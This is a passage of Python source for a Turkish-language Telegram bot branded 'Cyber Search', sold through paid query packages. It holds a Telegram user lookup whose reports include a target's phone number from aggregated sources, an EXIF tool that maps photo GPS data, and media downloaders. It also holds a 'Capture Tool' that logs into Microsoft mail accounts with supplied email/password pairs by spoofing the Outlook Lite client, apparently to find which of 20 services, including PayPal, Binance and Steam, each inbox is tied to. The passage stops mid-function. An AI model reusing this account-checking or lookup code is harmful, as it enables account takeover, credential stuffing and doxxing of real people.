    lines.append(f"  💚 Yakın Arkadaş      : {b(data.get('close_friend'))}")
    lines.append("")

    # ════════ 3. PROFİL FOTOĞRAFI ════════
    lines.append(" ┌─────────────────────────────────────────────┐")
    lines.append(" │  📸 PROFİL FOTOĞRAFI                        │")
    lines.append(" └─────────────────────────────────────────────┘")
    lines.append("")
    photo = data.get("photo")
    if isinstance(photo, dict):
        lines.append(f"  🖼️ Photo ID    : {s(photo.get('photo_id'))}")
        lines.append(f"  🌐 DC ID       : {s(photo.get('dc_id'))}")
        lines.append(f"  🎬 Video mu?   : {b(photo.get('has_video'))}")
        lines.append(f"  🔒 Personal    : {b(photo.get('personal'))}")
    else:
        lines.append("  ⚠️ Profil fotoğrafı yok veya gizli")
    lines.append("")

    # ════════ 4. SON GÖRÜLME ════════
    lines.append(" ┌─────────────────────────────────────────────┐")
    lines.append(" │  🕐 SON GÖRÜLME DURUMU                     │")
    lines.append(" └─────────────────────────────────────────────┘")
    lines.append("")
    status = data.get("status", {})
    if isinstance(status, dict):
        st = status.get("_", "Bilinmiyor")
        status_map = {
            "UserStatusRecently":  "🟢 Son zamanlarda online",
            "UserStatusOnline":    "🟢 Şu an online",
            "UserStatusOffline":   "⚫ Çevrimdışı",
            "UserStatusLastWeek":  "🟡 Son bir hafta içinde",
            "UserStatusLastMonth": "🟠 Son bir ay içinde",
            "UserStatusEmpty":     "❓ Belirsiz",
        }
        lines.append(f"  📌 Durum       : {status_map.get(st, st)}")
        if "was_online" in status and status["was_online"]:
            try:
                was = datetime.fromtimestamp(status["was_online"]).strftime("%d.%m.%Y %H:%M:%S")
                lines.append(f"  🕰️ Son Görülme : {was}")
            except Exception:
                lines.append(f"  🕰️ Son Görülme : {status.get('was_online')}")
    else:
        lines.append("  ⚠️ Durum bilgisi yok")
    lines.append("")

    # ════════ 5. HİKAYELER ════════
    if data.get("stories_hidden") or data.get("stories_unavailable"):
        lines.append(" ┌─────────────────────────────────────────────┐")
        lines.append(" │  📖 HİKAYELER                               │")
        lines.append(" └─────────────────────────────────────────────┘")
        lines.append("")
        lines.append(f"  👻 Gizli       : {b(data.get('stories_hidden'))}")
        lines.append(f"  🚫 Erişilemez  : {b(data.get('stories_unavailable'))}")
        if data.get("stories_max_id"):
            lines.append(f"  🔢 Max ID      : {s(data.get('stories_max_id'))}")
        lines.append("")

    # ════════ 6. ALTERNATİF KULLANICI ADLARI ════════
    usernames = data.get("usernames", [])
    if usernames:
        lines.append(" ┌─────────────────────────────────────────────┐")
        lines.append(" │  🔗 ALTERNATİF KULLANICI ADLARI             │")
        lines.append(" └─────────────────────────────────────────────┘")
        lines.append("")
        for i, u in enumerate(usernames, 1):
            if isinstance(u, dict):
                aktif = "✅ Aktif" if u.get("active") else "❌ Pasif"
                lines.append(f"  {i}. @{u.get('username', '—')}  [{aktif}]")
            else:
                lines.append(f"  {i}. {u}")
        lines.append("")

    # ════════ 7. KISITLAMA SEBEPLERİ ════════
    reasons = data.get("restriction_reason", [])
    if reasons:
        lines.append(" ┌─────────────────────────────────────────────┐")
        lines.append(" │  🚫 KISITLAMA SEBEPLERİ                     │")
        lines.append(" └─────────────────────────────────────────────┘")
        lines.append("")
        for i, r in enumerate(reasons, 1):
            if isinstance(r, dict):
                lines.append(f"  {i}. [{r.get('platform', '—')}]")
                lines.append(f"     Sebep : {r.get('reason', '—')}")
                if r.get("text"):
                    lines.append(f"     Açıklama: {r.get('text')}")
            else:
                lines.append(f"  {i}. {r}")
        lines.append("")

    # ════════ 8. EMOJI DURUMU ════════
    if data.get("emoji_status"):
        lines.append(" ┌─────────────────────────────────────────────┐")
        lines.append(" │  😀 EMOJI DURUMU                            │")
        lines.append(" └─────────────────────────────────────────────┘")
        lines.append("")
        lines.append(f"  {data.get('emoji_status')}")
        lines.append("")

    # ════════ FOOTER ════════
    lines.append(sep)
    lines.append(" 📌 Bu rapor @dijitaliz API'si kullanılarak oluşturuldu.")
    lines.append(" 👨‍💻 Developer : @dijitaliz")
    lines.append(" 🛡️ 🕵🏻 Cyber Search")
    lines.append(sep)
    return "\n".join(lines)


def tgid_summary_caption(username, data, user_id):
    """Sorgu sonrası gönderilen caption — EMOJİLİ."""
    free_left = max(0, TGID_FREE_LIMIT - tgid_get_free_used(user_id))
    balance   = tgid_get_balance(user_id)
    if user_id == ADMIN_ID:
        hak = "👑 Admin — Sınırsız"
    elif is_premium(user_id):
        hak = "⭐ Premium — Sınırsız"
    else:
        hak = f"🆓 Free: {free_left}/{TGID_FREE_LIMIT}  |  💰 Bakiye: {balance}"

    ad       = data.get("first_name") or "—"
    soyad    = data.get("last_name") or ""
    isim     = f"{ad} {soyad}".strip() or "—"
    kadi     = data.get("username") or "Yok"
    user_id_ = data.get("id", "—")
    prem     = "⭐ Evet" if data.get("premium") else "❌ Hayır"
    ver      = "✅ Evet" if data.get("verified") else "❌ Hayır"
    bot_mu   = "🤖 Evet" if data.get("bot") else "👤 Hayır"
    scam     = "🚨 EVET" if data.get("scam") else "✅ Hayır"
    fake     = "🎭 EVET" if data.get("fake") else "✅ Hayır"

    return (
        f"✅ <b>Telegram ID Sorgu Başarılı!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>@{kadi}</b>\n"
        f"📛 İsim: <b>{isim}</b>\n"
        f"🆔 ID: <code>{user_id_}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"⭐ Premium    : {prem}\n"
        f"✅ Doğrulanmış: {ver}\n"
        f"🤖 Bot        : {bot_mu}\n"
        f"🚨 Scam       : {scam}\n"
        f"🎭 Fake       : {fake}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 {hak}\n"
        f"📄 <i>Detaylı rapor TXT dosyasında</i>"
    )


def tgid_process_search(msg, bot_instance):
    """Birlesik Telegram ID Sorgu: gettg + Supabase Account ID + Vectra.
    Free kullanici 1 hak; hak bitince paket satin alma mesaji.
    """
    uid = msg.from_user.id
    username = (msg.text or "").strip().lstrip("@").strip()

    if not username:
        bot_instance.reply_to(msg, "❌ Geçersiz kullanıcı adı veya ID!")
        return
    if username.lower() in ("iptal", "cancel", "q", "çık", "cik"):
        bot_instance.reply_to(msg, "✅ İptal edildi.")
        return

    allowed, source = tgid_can_query(uid)
    if not allowed:
        free_left = max(0, TGID_FREE_LIMIT - tgid_get_free_used(uid))
        bot_instance.reply_to(
            msg,
            f"❌ <b>Sorgu hakkınız kalmadı!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆓 Free kalan: <b>{free_left}</b>/{TGID_FREE_LIMIT}\n"
            f"💰 Bakiye: <b>{tgid_get_balance(uid)}</b>\n\n"
            f"💎 <b>Paket satın almak için aşağıdaki butona bas:</b>",
            reply_markup=tgid_packages_kb(),
            parse_mode="HTML",
        )
        return

    wait = bot_instance.reply_to(
        msg,
        f"⏳ <code>{username}</code> sorgulanıyor...\n"
        f"<i>Sherlock</i>",
        parse_mode="HTML",
    )

    multi = tgid_multi_search(username)

    if not multi.get("any_ok"):
        txt = tgid_format_multi_html(multi, username)
        try:
            bot_instance.edit_message_text(txt, msg.chat.id, wait.message_id, parse_mode="HTML")
        except Exception:
            bot_instance.send_message(msg.chat.id, txt, parse_mode="HTML")
        tgid_log_query(uid, msg.from_user.username or "", username, "FAIL", "not found multi")
        return

    # Basarili: hak dus
    tgid_use_query(uid)
    txt = tgid_format_multi_html(multi, username)

    # gettg datasi varsa klasik TXT rapor da gonder
    g = multi.get("gettg")
    if g and isinstance(g, dict):
        queried_by = f"@{msg.from_user.username}" if msg.from_user.username else str(uid)
        report = tgid_build_txt_report(username, g, queried_by)
        # multi ozet ekle
        report += "\n\n" + "=" * 55 + "\nBIRLESIK KAYNAKLAR\n" + "=" * 55 + "\n"
        if multi.get("supabase"):
            s = multi["supabase"]
            report += f"[Sherlock] ID={s.get('account_id')} phone={s.get('phone')} name={s.get('first_name')} {s.get('last_name')}\n"
        if multi.get("vectra"):
            v = multi["vectra"]
            report += f"[Sherlock] ok={v.get('ok')}\n{(v.get('text') or '')[:800]}\n"
        fname = f"TG-ID_{username}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        try:
            with open(fname, "w", encoding="utf-8") as f:
                f.write(report)
            caption = tgid_summary_caption(username, g, uid)
            caption += "\n📡 <i>Kaynak: Sherlock</i>"
            with open(fname, "rb") as f:
                bot_instance.send_document(msg.chat.id, f, caption=caption, parse_mode="HTML")
            try:
                bot_instance.delete_message(msg.chat.id, wait.message_id)
            except Exception:
                pass
        except Exception as e:
            try:
                bot_instance.edit_message_text(txt, msg.chat.id, wait.message_id, parse_mode="HTML")
            except Exception:
                bot_instance.send_message(msg.chat.id, txt, parse_mode="HTML")
        finally:
            if os.path.exists(fname):
                try:
                    os.remove(fname)
                except Exception:
                    pass
        # HTML ozet de gonder
        try:
            bot_instance.send_message(msg.chat.id, txt, parse_mode="HTML")
        except Exception:
            pass
        tgid_log_query(uid, msg.from_user.username or "", username, "OK", f"ID={g.get('id')}")
    else:
        try:
            bot_instance.edit_message_text(txt, msg.chat.id, wait.message_id, parse_mode="HTML")
        except Exception:
            bot_instance.send_message(msg.chat.id, txt, parse_mode="HTML")
        detail = ""
        if multi.get("supabase"):
            detail = f"ACC={multi['supabase'].get('account_id')}"
        elif multi.get("vectra"):
            detail = "vectra"
        tgid_log_query(uid, msg.from_user.username or "", username, "OK", detail)


def tgid_show_my_stats(chat_id, uid, bot_instance):
    free_used = tgid_get_free_used(uid)
    free_left = max(0, TGID_FREE_LIMIT - free_used)
    balance   = tgid_get_balance(uid)
    total     = tgid_get_total(uid)

    txt = (
        f"📊 <b>TELEGRAM ID SORGU İSTATİSTİKLERİN</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔍 Toplam sorgu: <b>{total}</b>\n"
        f"🆓 Free kullanılan: <b>{free_used}</b>/{TGID_FREE_LIMIT}\n"
        f"🆓 Free kalan: <b>{free_left}</b>\n"
        f"💰 Bakiye: <b>{balance}</b>\n"
    )
    if uid == ADMIN_ID:
        txt += "\n👑 <b>Admin — Sınırsız</b>"
    elif is_premium(uid):
        txt += "\n⭐ <b>Premium — Sınırsız</b>"

    bot_instance.send_message(chat_id, txt, parse_mode="HTML")

# ══════════════════════════════════════════════════════════════
#  📸 EXIF METADATA MODÜLÜ
# ══════════════════════════════════════════════════════════════
def _exif_koordinat_cevir(deger, ref):
    try:
        d = float(deger[0]); m = float(deger[1]); s = float(deger[2])
        ondalik = d + (m / 60.0) + (s / 3600.0)
        if str(ref).upper() in ('S', 'W'):
            ondalik = -ondalik
        return round(ondalik, 7)
    except Exception:
        return None

def _exif_analiz(dosya_yolu):
    if not PIL_AVAILABLE:
        return None, "❌ Pillow kütüphanesi kurulu değil.\nKurmak için: <code>pip install Pillow</code>"
    try:
        img = Image.open(dosya_yolu)
        exif_ham = img._getexif()
    except Exception as e:
        return None, f"❌ Dosya okunamadı: {e}"
    if not exif_ham:
        return None, ("⚠️ Bu fotoğrafta EXIF verisi bulunamadı.\n"
                      "<i>Sosyal medyadan indirilmiş fotoğraflarda EXIF silinmiş olabilir.</i>")
    exif = {}; gps = {}
    for tag_id, val in exif_ham.items():
        tag = TAGS.get(tag_id, tag_id)
        if tag == "GPSInfo":
            if isinstance(val, dict):
                for gps_id, gps_val in val.items():
                    gps[GPSTAGS.get(gps_id, gps_id)] = gps_val
        else:
            exif[tag] = val
    marka = str(exif.get("Make", "Bilinmiyor")).strip()
    model = str(exif.get("Model", "Bilinmiyor")).strip()
    yazilim = str(exif.get("Software", "—")).strip()
    tarih = (exif.get("DateTimeOriginal") or exif.get("DateTime")
             or exif.get("DateTimeDigitized") or "Bilinmiyor")
    gen = (exif.get("ExifImageWidth") or exif.get("ImageWidth") or img.width)
    yuk = (exif.get("ExifImageHeight") or exif.get("ImageLength") or img.height)
    iso = exif.get("ISOSpeedRatings", "—")
    if isinstance(iso, (list, tuple)):
        iso = iso[0] if iso else "—"
    try: diyafram = f"f/{float(exif.get('FNumber')):.1f}"
    except: diyafram = "—"
    try:
        ov = float(exif.get("ExposureTime"))
        obturator = f"1/{int(round(1/ov))}s" if 0 < ov < 1 else f"{ov}s"
    except: obturator = "—"
    try: odak = f"{float(exif.get('FocalLength')):.0f} mm"
    except: odak = "—"
    flas = exif.get("Flash")
    if flas is not None:
        try: flas = "✅ Ateşlendi" if int(flas) & 1 else "❌ Ateşlenmedi"
        except: flas = "—"
    else: flas = "—"
    lens = exif.get("LensModel") or exif.get("LensMake") or "—"
    omap = {1:"Normal",2:"Ayna (Yatay)",3:"180° Döndürülmüş",4:"Ayna (Dikey)",
            5:"Ayna + 90° CW",6:"90° CW",7:"Ayna + 90° CCW",8:"90° CCW"}
    orientation = omap.get(exif.get("Orientation"), "—")
    enlem = boylam = harita = None; gps_tarih = None; gps_altitude = None
    if gps:
        enl_v = gps.get("GPSLatitude"); boy_v = gps.get("GPSLongitude")
        if enl_v and boy_v:
            enlem = _exif_koordinat_cevir(enl_v, gps.get("GPSLatitudeRef"))
            boylam = _exif_koordinat_cevir(boy_v, gps.get("GPSLongitudeRef"))
            if enlem is not None and boylam is not None:
                harita = f"https://www.google.com/maps?q={enlem},{boylam}"
        gd = gps.get("GPSDateStamp"); gt = gps.get("GPSTimeStamp")
        if gd and gt:
            try:
                h, m, s_ = [int(float(x)) for x in gt]
                gps_tarih = f"{gd} {h:02d}:{m:02d}:{s_:02d} UTC"
            except: gps_tarih = str(gd)
        alt = gps.get("GPSAltitude"); aref = gps.get("GPSAltitudeRef", 0)
        if alt is not None:
            try:
                av = float(alt)
                if int(aref) == 1: av = -av
                gps_altitude = f"{av:.1f} m"
            except: pass
    return {
        "marka":marka,"model":model,"yazilim":yazilim,"tarih":tarih,
        "genislik":gen,"yukseklik":yuk,"iso":iso,"diyafram":diyafram,
        "obturator":obturator,"odak":odak,"flas":flas,"lens":lens,
        "orientation":orientation,"enlem":enlem,"boylam":boylam,
        "harita":harita,"gps_var":bool(gps),"gps_tarih":gps_tarih,
        "gps_altitude":gps_altitude,"toplam_etiket":len(exif),
    }, None

def _exif_mesaj_olustur(d):
    cihaz = f"{d['marka']} {d['model']}".strip()
    if cihaz.lower() in ("bilinmiyor bilinmiyor", "bilinmiyor", ""):
        cihaz = "Bilinmiyor"
    msg = (f"📸 <b>EXIF METADATA ANALİZİ</b>\n{'━' * 28}\n"
           f"📱 <b>Cihaz:</b> <code>{cihaz}</code>\n"
           f"🔧 <b>Yazılım:</b> <code>{d['yazilim']}</code>\n"
           f"📅 <b>Çekim Tarihi:</b> <code>{d['tarih']}</code>\n")
    if d.get("lens") and d["lens"] != "—":
        msg += f"🔭 <b>Lens:</b> <code>{d['lens']}</code>\n"
    msg += (f"\n<b>📐 Teknik Detaylar</b>\n{'─' * 20}\n"
            f"🖼 <b>Boyut:</b> <code>{d['genislik']} × {d['yukseklik']} px</code>\n"
            f"🎯 <b>ISO:</b> <code>{d['iso']}</code>\n"
            f"📷 <b>Diyafram:</b> <code>{d['diyafram']}</code>\n"
            f"⏱ <b>Obtüratör:</b> <code>{d['obturator']}</code>\n"
            f"🔭 <b>Odak Uzaklığı:</b> <code>{d['odak']}</code>\n"
            f"⚡ <b>Flaş:</b> {d['flas']}\n"
            f"🔄 <b>Yönlendirme:</b> <code>{d['orientation']}</code>\n"
            f"🏷 <b>Toplam Etiket:</b> <code>{d.get('toplam_etiket', 0)}</code>\n")
    if d["harita"]:
        msg += (f"<b>📍 GPS KOORDİNATLARI</b>\n{'─' * 20}\n"
                f"🌐 <b>Enlem:</b> <code>{d['enlem']}</code>\n"
                f"🌐 <b>Boylam:</b> <code>{d['boylam']}</code>\n")
        if d.get("gps_altitude"): msg += f"⛰ <b>Rakım:</b> <code>{d['gps_altitude']}</code>\n"
        if d.get("gps_tarih"): msg += f"🕐 <b>GPS Zamanı:</b> <code>{d['gps_tarih']}</code>\n"
        msg += f"🗺 <b>Harita:</b> <a href='{d['harita']}'>Google Maps'te Gör</a>\n"
    else:
        msg += f"📍 <b>GPS:</b> <code>Konum verisi bulunamadı</code>\n"
    msg += f"{'━' * 28}\n🤖 <i>🕵🏻 Cyber Search | @dijitaliz</i>"
    return msg

# ══════════════════════════════════════════════════════════════
#  🎵 MÜZİK İNDİRİCİ
# ══════════════════════════════════════════════════════════════
MUSIC_LOCK = threading.Lock()

def _youtube_ara(sorgu):
    try:
        q = quote(sorgu)
        html = requests.get(
            f"https://www.youtube.com/results?search_query={q}",
            headers={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"},
            timeout=15, verify=False).text
        matches = re.findall(r'/watch\?v=([a-zA-Z0-9_-]{11})', html)
        if matches:
            return f"https://www.youtube.com/watch?v={matches[0]}"
        return None
    except Exception as e:
        print(f"[MUSIC SEARCH ERROR] {e}")
        return None

def _muzik_indir(sorgu):
    if "youtube.com" in sorgu or "youtu.be" in sorgu:
        url = sorgu
    else:
        url = _youtube_ara(sorgu)
    if not url:
        return {"ok": False, "error": "❌ Şarkı bulunamadı, farklı bir isim dene."}
    os.makedirs("muzikler", exist_ok=True)
    try:
        subprocess.run(["ffmpeg","-version"], stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL, timeout=5)
        ffmpeg_available = True
    except Exception:
        ffmpeg_available = False
    if ffmpeg_available:
        formats = [{'format':'bestaudio/best','postprocessors':[{'key':'FFmpegExtractAudio','preferredcodec':'mp3','preferredquality':'192'}]}]
    else:
        formats = [{'format':'bestaudio[ext=m4a]/bestaudio[ext=webm]/bestaudio[ext=opus]/bestaudio/best'}]
    last_error = None; info = None; dosya_adi = None
    for opts in formats:
        try:
            ydl_opts = _ytdlp_common_opts()
            ydl_opts.update({'outtmpl':'muzikler/%(id)s.%(ext)s','max_filesize':50*1024*1024})
            ydl_opts.update(opts)
            with yt_dlp.YoutubeDL(ydl_opts) as ydl:
                info = ydl.extract_info(url, download=True)
                dosya_adi = ydl.prepare_filename(info)
                base, _ = os.path.splitext(dosya_adi)
                for ext in [".mp3",".m4a",".webm",".opus",".ogg"]:
                    if os.path.exists(base + ext):
                        dosya_adi = base + ext; break
                if dosya_adi and os.path.exists(dosya_adi): break
                else: dosya_adi = None
        except Exception as e:
            last_error = str(e); print(f"[MUSIC DL FORMAT ERROR] {e}"); continue
    if not dosya_adi or not os.path.exists(dosya_adi):
        return {"ok": False, "error": f"❌ İndirme başarısız: {last_error or 'bilinmeyen hata'}"}
    size = os.path.getsize(dosya_adi)
    if size > 50 * 1024 * 1024:
        try: os.remove(dosya_adi)
        except: pass
        return {"ok": False, "error": f"❌ Dosya çok büyük ({size/(1024*1024):.1f}MB). Limit: 50MB."}
    if size < 1024:
        try: os.remove(dosya_adi)
        except: pass
        return {"ok": False, "error": "❌ İndirilen dosya bozuk (çok küçük)."}
    return {"ok":True,"path":dosya_adi,"title":info.get("title","Bilinmeyen Şarkı"),
            "uploader":info.get("uploader","Bilinmiyor"),
            "duration":info.get("duration") or 0,
            "thumbnail":info.get("thumbnail"),"url":url}

def _process_music(msg, bot_instance):
    uid = msg.from_user.id
    if is_banned(uid):
        bot_instance.reply_to(msg, f"🚫 **YASAKLANDINIZ!**\nSebep: {get_ban_reason(uid)}"); return
    parts = msg.text.split(' ', 1)
    if len(parts) < 2:
        bot_instance.reply_to(msg,
            "🎵 **Müzik İndirici**\n━━━━━━━━━━━━━━━━━━━━━\n"
            "📌 **Kullanım:**\n`/sarki Sanatçı Şarkı`\n`/sarki https://youtube.com/...`\n"
            "🎯 **Örnekler:**\n`/sarki Tarkan Dudu`\n`/sarki Hadise Feryat`\n"
            "📁 Format: `.mp3` (ffmpeg varsa) / `.m4a`")
        return
    sorgu = parts[1].strip()
    durum = bot_instance.reply_to(msg, f"🔍 `{sorgu}` aranıyor...")
    try:
        bot_instance.edit_message_text(f"🎧 **İndiriliyor...**\n`{sorgu}`\n<i>30-60 saniye sürebilir.</i>",
                                       msg.chat.id, durum.message_id)
        result = _muzik_indir(sorgu)
        if not result["ok"]:
            bot_instance.edit_message_text(result.get("error","❌ Bilinmeyen hata!"),
                                           msg.chat.id, durum.message_id); return
        baslik = result["title"]; sanatci = result["uploader"]
        sure = result["duration"]; sure_txt = f"{int(sure//60)}:{int(sure%60):02d}" if sure else "?"
        thumb_path = None
        if result.get("thumbnail"):
            try:
                td = requests.get(result["thumbnail"], timeout=10, verify=False).content
                thumb_path = f"muzikler/thumb_{uid}_{int(time.time())}.jpg"
                with open(thumb_path, "wb") as f: f.write(td)
            except: thumb_path = None
        ext = os.path.splitext(result["path"])[1].replace(".","") or "m4a"
        caption = (f"🎵 **{baslik}**\n━━━━━━━━━━━━━━━━━━━━━\n"
                   f"👤 **Sanatçı:** {sanatci}\n⏱ **Süre:** {sure_txt}\n"
                   f"💽 **Format:** `.{ext}`\n🔗 [YouTube'da Aç]({result['url']})")
        with open(result["path"], "rb") as sarki:
            thumb_file = open(thumb_path, "rb") if thumb_path and os.path.exists(thumb_path) else None
            try:
                bot_instance.send_audio(msg.chat.id, sarki, caption=caption,
                                        title=baslik[:60], performer=sanatci[:60],
                                        duration=int(sure) if sure else 0, thumb=thumb_file)
            finally:
                if thumb_file: thumb_file.close()
                try: os.remove(result["path"])
                except: pass
                if thumb_path and os.path.exists(thumb_path):
                    try: os.remove(thumb_path)
                    except: pass
        try: bot_instance.delete_message(msg.chat.id, durum.message_id)
        except: pass
        print(f"✅ MÜZİK GÖNDERİLDİ | {get_user_name(uid)} | {baslik}")
    except Exception as e:
        print(f"[MUSIC ERROR] {e}")
        try: bot_instance.edit_message_text(f"❌ **Hata:** `{e}`", msg.chat.id, durum.message_id)
        except: bot_instance.reply_to(msg, f"❌ Hata: `{e}`")

# ══════════════════════════════════════════════════════════════
#  🎥 VİDEO İNDİRİCİ
# ══════════════════════════════════════════════════════════════
def _download_video(link):
    os.makedirs("downloads", exist_ok=True)
    ydl_opts = _ytdlp_common_opts()
    ydl_opts.update({
        "format":"bestvideo[ext=mp4]+bestaudio[ext=m4a]/best[ext=mp4]/best",
        "outtmpl":os.path.join("downloads","%(id)s.%(ext)s"),
        "max_filesize":50*1024*1024,
    })
    try:
        with YoutubeDL(ydl_opts) as ydl:
            info = ydl.extract_info(link, download=True)
            if "requested_downloads" in info and info["requested_downloads"]:
                path = info["requested_downloads"][0]["filepath"]
            else:
                path = ydl.prepare_filename(info)
            if not os.path.exists(path):
                base, _ = os.path.splitext(path)
                for ext in [".mp4",".mkv",".webm"]:
                    if os.path.exists(base + ext):
                        path = base + ext; break
            if not os.path.exists(path):
                return {"ok": False, "err": "İndirilen video dosyası bulunamadı."}
            size = os.path.getsize(path)
            if size > 50 * 1024 * 1024:
                os.remove(path)
                return {"ok": False, "err": f"Video boyutu ({size/(1024*1024):.1f}MB) 50MB limitini aşıyor."}
            return {"ok":True,"path":path,"title":info.get("title","Video"),
                    "size":f"{size/(1024*1024):.1f}MB","dur":info.get("duration","?"),
                    "upl":info.get("uploader","?")}
    except Exception as e:
        return {"ok": False, "err": str(e)}

def _process_video(msg, bot_instance):
    uid = msg.from_user.id
    link = msg.text.strip()
    if not link.startswith(("http://","https://")):
        bot_instance.reply_to(msg, s(uid, "invalid_link")); return
    sm = bot_instance.reply_to(msg, s(uid, "video_wait"))
    res = _download_video(link)
    if not res["ok"]:
        bot_instance.edit_message_text(s(uid, "video_err", err=res["err"]), msg.chat.id, sm.message_id); return
    cap = s(uid, "video_caption", title=res["title"][:60], size=res["size"], dur=res["dur"], upl=res["upl"])
    try:
        with open(res["path"], "rb") as f:
            bot_instance.send_video(msg.chat.id, f, caption=cap, supports_streaming=True, timeout=120)
    except Exception as e:
        bot_instance.edit_message_text(f"❌ Gönderme hatası: {e}", msg.chat.id, sm.message_id)
    finally:
        if os.path.exists(res["path"]): os.remove(res["path"])
        try: bot_instance.delete_message(msg.chat.id, sm.message_id)
        except: pass

# ══════════════════════════════════════════════════════════════
#  CAPTURE TOOL
# ══════════════════════════════════════════════════════════════
CAPTURE_APPS = {
    1:'security@facebookmail.com', 2:'security@mail.instagram.com', 3:'noreply@pubgmobile.com',
    4:'nintendo-noreply@ccg.nintendo.com', 5:'register@account.tiktok.com', 6:'info@x.com',
    7:'service@paypal.com.br', 8:'do-not-reply@ses.binance.com', 9:'info@account.netflix.com',
    10:'reply@txn-email.playstation.com', 11:'noreply@id.supercell.com', 12:'help@acct.epicgames.com',
    13:'no-reply@spotify.com', 14:'noreply@rockstargames.com', 15:'xboxreps@engage.xbox.com',
    16:'account-security-noreply@accountprotection.microsoft.com', 17:'noreply@steampowered.com',
    18:'accounts@roblox.com', 19:'EA@e.ea.com', 20:'no-reply@bitkub.com'
}
CAPTURE_NAMES = {
    1:"Facebook",2:"Instagram",3:"PUBG",4:"Konami",5:"TikTok",6:"Twitter",7:"PayPal",8:"Binance",
    9:"Netflix",10:"PlayStation",11:"Supercell",12:"Epic Games",13:"Spotify",14:"Rockstar",15:"Xbox",
    16:"Microsoft",17:"Steam",18:"Roblox",19:"EA Sports",20:"Bitkub"
}
CAPTURE_KEYWORDS = list(CAPTURE_NAMES.values())
CAPTURE_RUNNING = False
CAPTURE_LOCK = threading.Lock()
CAPTURE_RESULTS = {}
CAPTURE_HIT = 0; CAPTURE_BAD = 0; CAPTURE_PROCESSED = 0

def capture_keyboard(user_id):
    mk = InlineKeyboardMarkup(row_width=2)
    is_prem = is_premium(user_id)
    mk.add(_sep("PLATFORM SECINIZ"))
    if is_prem:
        mk.add(_btn("Tum Platformlar", "capture_all", "success", icon="search"))
    else:
        mk.add(_btn("Tum Platformlar (Premium)", "noop", "danger", icon="premium"))
    for i in range(1, 21, 2):
        if i + 1 <= 20:
            mk.add(
                _btn(f"{i}. {CAPTURE_NAMES[i]}", f"capture_{i}", "primary", icon="camera"),
                _btn(f"{i+1}. {CAPTURE_NAMES[i+1]}", f"capture_{i+1}", "primary", icon="camera"),
            )
        else:
            mk.add(_btn(f"{i}. {CAPTURE_NAMES[i]}", f"capture_{i}", "primary", icon="camera"))
    if not is_prem:
        mk.add(_btn("Premium Satin Al (400)", "buy_premium", "success", icon="premium"))
    mk.add(_btn("Geri", "goto_hotmail", "danger", icon="back"))
    return mk


def capture_get_token(email, password):
    try:
        headers = {
            "Connection":"keep-alive","Upgrade-Insecure-Requests":"1",
            "User-Agent":"Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "return-client-request-id":"false","client-request-id":"205740b4-7709-4500-a45b-b8e12f66c738",
            "x-ms-sso-ignore-sso":"1","correlation-id":str(uuid.uuid4()),
            "x-client-ver":"1.1.0+9e54a0d1","x-client-os":"28",
            "x-client-sku":"MSAL.xplat.android","x-client-src-sku":"MSAL.xplat.android",
            "X-Requested-With":"com.microsoft.outlooklite",
            "Sec-Fetch-Site":"none","Sec-Fetch-Mode":"navigate","Sec-Fetch-User":"?1","Sec-Fetch-Dest":"document",
            "Accept-Encoding":"gzip, deflate","Accept-Language":"en-US,en;q=0.9",
        }
        response = requests.get("https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?client_info=1&haschrome=1&login_hint="+str(email)+"&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D", headers=headers)
        cookies = response.cookies.get_dict()
        url = response.text.split("urlPost:'")[1].split("'")[0]
        ppft = response.text.split('name="PPFT" id="i0327" value="')[1].split("',")[0]
        ad = response.url.split('haschrome=1')[0]
        data = f"i13=1&login={email}&loginfmt={email}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={password}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT={ppft}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960"
        login_headers = {
            "Host":"login.live.com","Connection":"keep-alive","Content-Length":str(len(data)),
            "Cache-Control":"max-age=0","Upgrade-Insecure-Requests":"1",
            "Origin":"https://login.live.com","Content-Type":"application/x-www-form-urlencoded",
            "User-Agent":"Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "X-Requested-With":"com.microsoft.outlooklite",
            "Sec-Fetch-Site":"same-origin","Sec-Fetch-Mode":"navigate","Sec-Fetch-User":"?1","Sec-Fetch-Dest":"document",
            "Referer":f"{ad}haschrome=1","Accept-Encoding":"gzip, deflate","Accept-Language":"en-US,en;q=0.9",
            "Cookie":f"MSPRequ={cookies['MSPRequ']};uaid={cookies['uaid']}; RefreshTokenSso={cookies['RefreshTokenSso']}; MSPOK={cookies['MSPOK']}; OParams={cookies['OParams']}; MicrosoftApplicationsTelemetryDeviceId={uuid}"
        }
